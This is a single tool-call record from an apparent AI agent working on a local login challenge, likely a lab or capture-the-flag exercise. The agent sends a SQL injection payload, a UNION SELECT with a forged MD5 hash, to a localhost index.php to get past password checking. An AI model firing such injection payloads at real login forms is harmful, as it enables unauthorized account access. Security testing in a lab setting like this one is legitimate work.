# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用MD5()函数伪造hash匹配后端校验逻辑

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; success when response contains 'Success' confirming MD5 hash comparison bypass; if 'password' then hash algorithm differs (try sha1); if 'username' then UNION syntax broken","directly_call_identifier":"union_md5_fake_hash","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' UNION SELECT MD5('testpass123')#\u0026password=testpass123\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/index.php"},"human_readable_thought":"用MD5()函数伪造hash匹配后端校验逻辑","next_movements":[{"content":"用SQL MD5()函数伪造hash: username=' UNION SELECT MD5('testpass123')#\u0026password=testpass123，若仍失败则UNION路径彻底证伪","id":"union_md5_attempt","op":"doing"}]}
```

